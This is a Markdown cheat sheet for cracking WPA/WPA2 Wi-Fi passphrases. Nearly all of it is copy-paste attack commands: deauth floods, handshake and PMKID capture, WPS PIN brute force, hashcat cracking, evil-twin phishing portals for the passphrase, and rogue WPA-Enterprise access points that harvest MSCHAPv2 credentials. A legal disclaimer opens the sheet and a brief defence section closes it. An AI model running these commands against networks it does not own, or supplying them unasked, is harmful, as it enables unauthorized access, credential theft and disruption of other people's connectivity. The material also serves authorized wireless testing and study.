# Wi-Fi Cracking (WPA/WPA2)

Capturing a WPA/WPA2 handshake (or PMKID) and recovering the passphrase offline.

**Only test networks you own.** Capturing handshakes, sending deauth frames, or
cracking passphrases on networks you don't own is illegal almost everywhere —
deauth actively disrupts other people. Use your own router or a lab AP.

---

## The tools

| Tool | Role |
|---|---|
| `airmon-ng` | enable monitor mode |
| `airodump-ng` | scan + capture packets/handshakes |
| `aireplay-ng` | inject frames (e.g. deauth) |
| `aircrack-ng` | crack the handshake against a wordlist |
| `hcxdumptool` / `hcxpcapngtool` | capture + convert for hashcat (PMKID) |
| `hashcat` | GPU cracking |
| `wifite` / `airgeddon` | automate the whole flow |

Interfaces: `lo` = loopback, `eth0` = ethernet, `wlan0` = Wi-Fi (monitor mode
usually renames it `wlan0mon`).

## Method A — aircrack-ng (handshake)

**1. Monitor mode**
```bash
ip a                             # find your wireless interface
sudo airmon-ng check kill        # stop interfering services
sudo airmon-ng start wlan0       # -> wlan0mon
```

**2. Scan for your target**
```bash
sudo airodump-ng wlan0mon        # note the BSSID (MAC) and CH (channel), Ctrl+C
```

**3. Capture the handshake**
```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
#   -c 6        channel (use yours)
#   --bssid     the AP's MAC
#   -w capture  output prefix -> capture-01.cap
```
Wait for `WPA handshake:` top-right.

**4. (Optional) force a handshake with deauth** — second terminal:
```bash
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
#   -0 5  five deauth bursts (don't spam)
#   -a    AP BSSID    -c  client MAC (omit -c to hit all clients)
```

**5. Verify and crack**
```bash
aircrack-ng capture-01.cap                                   # confirm a handshake is in the file
aircrack-ng capture-01.cap -w /usr/share/wordlists/rockyou.txt   # crack
#   rockyou: sudo gunzip /usr/share/wordlists/rockyou.txt.gz  (once)
```
`KEY FOUND!` means it was in the wordlist. No result = the capture is fine, you
just need a better wordlist.

## Method B — PMKID + hashcat (often no client needed)

```bash
sudo hcxdumptool -i wlan0mon -o capture.pcapng            # capture (PMKID/handshake)
hcxpcapngtool -o hash.hc22000 capture.pcapng              # convert to hashcat format
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt   # mode 22000 = WPA
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/best64.rule   # with a rule set
```

## WPS attacks (if WPS is enabled)

```bash
sudo wash -i wlan0mon                                     # list APs with WPS on
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv          # brute-force the WPS PIN
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF                  # alternative to reaver
```

## Wordlist generation

```bash
crunch 8 8 0123456789 -o digits.txt                       # all 8-digit numbers
crunch 8 12 -t Pass@%%%% -o masks.txt                     # pattern-based
# hashcat masks (mode 22000): e.g. ?d?d?d?d?d?d?d?d for 8 digits
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d
```

## WPS Pixie-Dust (fast when vulnerable)

```bash
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1 -vv    # pixie-dust attack
sudo wash -i wlan0mon                                    # find WPS-enabled APs first
```

## WEP (legacy, if you ever meet it)

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wep wlan0mon
sudo aireplay-ng -3 -b AA:BB:CC:DD:EE:FF wlan0mon        # ARP replay to gather IVs
aircrack-ng wep-01.cap                                    # cracks once enough IVs collected
```

## Scanning / recon

```bash
sudo airodump-ng wlan0mon                 # built-in scanner
sudo kismet -c wlan0mon                   # rich wireless recon (web UI)
sudo bettercap -iface wlan0               # then: wifi.recon on; wifi.show
sudo iw dev wlan0 scan | grep SSID        # quick scan without monitor mode
```

## Evil twin / WPA-Enterprise (lab only)

```bash
sudo airbase-ng -e "FreeWiFi" -c 6 wlan0mon       # fake AP
sudo eaphammer --cert-wizard                       # then --interface wlan0 -e CorpWiFi (WPA-ent creds)
sudo hostapd-wpe hostapd-wpe.conf                  # rogue WPA-Enterprise AP (capture MSCHAPv2)
sudo wifiphisher                                   # automated evil-twin + captive portal
sudo fluxion                                       # menu-driven evil twin / handshake
```

## De-auth / disruption testing

```bash
sudo mdk4 wlan0mon d -b blacklist.txt              # targeted deauth (lab)
sudo aireplay-ng -0 0 -a AA:BB:CC:DD:EE:FF wlan0mon  # continuous deauth (0 = non-stop)
```

## Handshake verification helpers

```bash
cowpatty -r capture-01.cap -f rockyou.txt -s "SSID"   # alternative cracker/verifier
pyrit -r capture-01.cap analyze                        # check handshakes in a capture
hcxpcapngtool -o hash.hc22000 capture.pcapng           # convert for hashcat
```

## Automated / all-in-one

```bash
sudo wifite                      # scan, pick a target, auto-capture + crack
sudo wifite --wpa --dict rockyou.txt --kill   # WPA only, kill interfering procs
sudo airgeddon                   # menu-driven suite (handshake, PMKID, evil twin, WPS)
sudo bettercap -iface wlan0      # modern net-recon/attack framework
```

## Restore networking

```bash
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager
```

---

# Advanced

## Handshake vs PMKID (know what you're capturing)

- **4-way handshake** needs a client to (re)associate — hence the deauth. You crack
  the MIC over the EAPOL frames; you need frames M1+M2 (ideally the full 4).
- **PMKID** (client-less) is in the AP's first EAPOL frame (RSN PMKID field). No
  client or deauth required if the AP includes it — faster and quieter.

```bash
sudo hcxdumptool -i wlan0mon --enable_status=1 -o cap.pcapng   # grabs PMKID + handshakes
hcxpcapngtool -o hash.hc22000 cap.pcapng
hcxpcapngtool --all -o hash.hc22000 cap.pcapng                 # keep everything
```

## hashcat tuning for WPA (mode 22000)

```bash
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d            # 8-digit keyspace
hashcat -m 22000 hash.hc22000 -a 3 -1 ?l?u ?1?1?1?1?1?1        # custom charset
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/d3ad0ne.rule
hashcat -m 22000 hash.hc22000 rockyou.txt -r best64.rule -r toggles.rule  # stack rules
hashcat -m 22000 hash.hc22000 --stdout rockyou.txt -r rule    # preview mangled candidates
hashcat -m 22000 hash.hc22000 -w 3 -O                          # workload + optimised kernel
# ISP default-password masks are gold: e.g. UPC -> ?u?u?u?u?u?d?d?d?d?d?d
```

## Evil twin / rogue AP & captive portals

```bash
# karma-style: answer every probe request (devices auto-join known SSIDs)
sudo eaphammer --interface wlan0 --auto --essid FreeWiFi --captive-portal
sudo airbase-ng -c 6 -e "CorpWiFi" -P wlan0mon        # -P responds to all probes
sudo wifiphisher -e "CorpWiFi" -p firmware-upgrade    # phishing portal for the PSK
```

## WPA-Enterprise (EAP) attacks

```bash
# rogue RADIUS to capture MSCHAPv2 from PEAP/EAP-TTLS, then crack
sudo hostapd-wpe hostapd-wpe.conf
#   -> yields user::domain:challenge:response:challenge  ->  asleap / hashcat -m 5500
sudo eaphammer -i wlan0 --channel 6 --auth wpa-eap --essid Corp --creds
# relay/GTC downgrade to grab plaintext creds where clients don't validate the cert
```

## WPA3 / SAE reality

- WPA3-SAE isn't offline-crackable from a handshake. Real avenues: **transition-mode
  downgrade** (force the WPA2 side of a mixed network), **Dragonblood** side-channel/
  downgrade bugs on unpatched gear, or evil-twin social engineering for the passphrase.
- **PMF/802.11w**: when enforced, classic deauth is ignored — use client-less PMKID,
  or target association/beacon-based techniques instead.

## Channel & discovery tradecraft

```bash
sudo airodump-ng wlan0mon --band abg          # hop 2.4 + 5 GHz
sudo airodump-ng -c 1,6,11 wlan0mon           # lock to common channels (don't miss the handshake)
# reveal a hidden SSID: deauth a client and watch the probe/assoc reveal it
```

## Defending your own Wi-Fi (blue team)

- Use **WPA3**, or WPA2 with a **long random passphrase** (20+ chars beats any wordlist).
- **Disable WPS** — the PIN is brute-forceable.
- Pick a passphrase that won't appear in `rockyou.txt` or any leak list.
- For business networks use **WPA2/3-Enterprise (802.1X)** instead of a shared key.
- Enable **PMF / 802.11w** (management frame protection) to blunt deauth attacks.

---

<div align="center">

**Author | Gresa Hisa**

</div>
